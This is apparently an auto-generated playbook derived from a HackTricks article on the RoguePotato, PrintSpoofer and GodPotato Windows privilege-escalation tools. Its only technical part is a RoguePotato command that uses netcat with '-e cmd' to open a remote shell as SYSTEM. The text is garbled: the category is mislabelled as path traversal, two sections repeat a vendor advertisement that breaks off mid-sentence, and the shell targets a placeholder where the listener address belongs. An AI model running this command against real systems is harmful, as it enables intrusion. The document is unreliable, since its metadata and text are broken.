# RoguePotato, PrintSpoofer, SharpEfsPotato, GodPotato

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ED0C4A72D03AFD54`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/windows-local-privilege-escalation/roguepotato-and-printspoofer.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/windows-local-privilege-escalation/roguepotato-and-printspoofer.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %} {% hint style="warning" %} JuicyPotato doesn't work on Windows Server 2019 and Windows 10 build 1809 onwards. However, PrintSpoofer, RoguePotato, SharpEfsPotato, GodPotato can be used to leverage the same privileges and gain NT AUTHORITY\SYSTEM level access. This blog post goes in-depth on the PrintSpoof

## Concept

WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %} {% hint style="warning" %} JuicyPotato doesn't work on Windows Server 2019 and Windows 10 build 1809 onwards. However, PrintSpoofer, RoguePotato, SharpEfsPotato, GodPotato can be used to leverage the same privileges and gain NT AUTHORITY\SYSTEM level access. This blog post goes in-depth on the PrintSpoof

## Objective

Reproduce the documented solution for RoguePotato, PrintSpoofer, SharpEfsPotato, GodPotato and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- RoguePotato

## Tools

netcat

## Phases

### analysis: RoguePotato

{% code overflow="wrap" %}

```bash
c:\RoguePotato.exe -r {target_ip} -c "c:\tools\nc.exe {target_ip} 443 -e cmd" -l 9999
# In some old versions you need to use the "-f" param
c:\RoguePotato.exe -r {target_ip} -c "c:\tools\nc.exe {target_ip} 443 -e cmd" -f 9999
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/windows-local-privilege-escalation/roguepotato-and-printspoofer.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/windows-local-privilege-escalation/roguepotato-and-printspoofer.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
